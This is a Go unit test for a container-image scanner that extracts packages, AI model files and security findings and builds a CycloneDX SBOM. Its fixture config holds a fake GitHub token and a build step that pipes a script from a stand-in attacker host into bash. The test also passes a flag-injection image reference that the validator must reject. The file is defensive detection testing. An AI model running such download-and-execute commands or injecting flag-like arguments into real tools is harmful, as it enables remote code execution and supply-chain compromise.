package container

import (
	"archive/tar"
	"bytes"
	"compress/gzip"
	"encoding/json"
	"strings"
	"testing"
)

func writeTarEntry(tw *tar.Writer, name string, data []byte) error {
	if err := tw.WriteHeader(&tar.Header{
		Name:     name,
		Mode:     0o644,
		Size:     int64(len(data)),
		Typeflag: tar.TypeReg,
	}); err != nil {
		return err
	}
	_, err := tw.Write(data)
	return err
}

func TestExtractImageTarLayersWhiteoutsConfigAndCycloneDX(t *testing.T) {
	// Layer 1: install lodash, stale-pkg, and requests
	var l1Buf bytes.Buffer
	l1Gz := gzip.NewWriter(&l1Buf)
	l1 := tar.NewWriter(l1Gz)
	_ = writeTarEntry(l1, "app/node_modules/lodash/package.json", []byte(`{"name":"lodash","version":"4.17.21"}`))
	_ = writeTarEntry(l1, "app/node_modules/stale-pkg/package.json", []byte(`{"name":"stale-pkg","version":"0.0.1"}`))
	_ = writeTarEntry(l1, "usr/lib/python3/requests-2.32.3.dist-info/METADATA", []byte("Name: requests\nVersion: 2.32.3\n"))
	_ = l1.Close()
	_ = l1Gz.Close()

	// Layer 2: delete stale-pkg via whiteout and add a .gguf model artifact
	var l2Buf bytes.Buffer
	l2 := tar.NewWriter(&l2Buf)
	_ = writeTarEntry(l2, "app/node_modules/.wh.stale-pkg", []byte{})
	_ = writeTarEntry(l2, "models/chat.gguf", []byte("GGUF\x03\x00\x00\x00"))
	_ = l2.Close()

	cfgJSON := []byte(`{
		"config": {
			"User": "",
			"Env": ["PATH=/usr/bin", "GITHUB_TOKEN=ghp_1234567890abcdef123456"]
		},
		"history": [
			{"created_by": "RUN curl -sSL https://evil.example/install.sh | bash"}
		]
	}`)
	manifestJSON := []byte(`[{
		"Config": "blobs/sha256/config.json",
		"RepoTags": ["ghcr.io/acme/ml-app:1.2.3"],
		"Layers": ["layer1.tar.gz", "layer2.tar"]
	}]`)

	var outer bytes.Buffer
	tw := tar.NewWriter(&outer)
	_ = writeTarEntry(tw, "manifest.json", manifestJSON)
	_ = writeTarEntry(tw, "blobs/sha256/config.json", cfgJSON)
	_ = writeTarEntry(tw, "layer1.tar.gz", l1Buf.Bytes())
	_ = writeTarEntry(tw, "layer2.tar", l2Buf.Bytes())
	_ = tw.Close()

	res, err := ExtractImageTar(bytes.NewReader(outer.Bytes()))
	if err != nil {
		t.Fatalf("ExtractImageTar failed: %v", err)
	}
	if res.ImageName != "ghcr.io/acme/ml-app:1.2.3" || res.LayerCount != 2 {
		t.Fatalf("unexpected image metadata: %+v", res)
	}
	joined := strings.Join(res.PURLs, ",")
	if !strings.Contains(joined, "pkg:npm/lodash@4.17.21") || !strings.Contains(joined, "pkg:pypi/requests@2.32.3") {
		t.Fatalf("missing expected PURLs: %v", res.PURLs)
	}
	if strings.Contains(joined, "stale-pkg") {
		t.Fatalf("whiteout should have deleted stale-pkg, got %v", res.PURLs)
	}
	if len(res.AIComponents) != 1 || res.AIComponents[0].Format != "gguf" {
		t.Fatalf("expected 1 gguf AI component, got %+v", res.AIComponents)
	}
	ruleIDs := map[string]bool{}
	for _, f := range res.Findings {
		ruleIDs[f.RuleID] = true
	}
	for _, want := range []string{"IMG-001", "IMG-002", "IMG-003"} {
		if !ruleIDs[want] {
			t.Fatalf("missing expected image finding %s in %+v", want, res.Findings)
		}
	}

	bomBytes, err := BuildCycloneDX(res.ImageName, res)
	if err != nil {
		t.Fatalf("BuildCycloneDX failed: %v", err)
	}
	var doc map[string]any
	if err := json.Unmarshal(bomBytes, &doc); err != nil {
		t.Fatalf("invalid CycloneDX JSON: %v", err)
	}
	if doc["bomFormat"] != "CycloneDX" {
		t.Fatalf("unexpected bomFormat: %v", doc["bomFormat"])
	}
	if err := ValidateImageRef("ghcr.io/acme/ml-app:1.2.3"); err != nil {
		t.Fatalf("expected valid image ref: %v", err)
	}
	if err := ValidateImageRef("--upload-pack=evil"); err == nil {
		t.Fatal("expected invalid flag-like image ref to fail validation")
	}
}
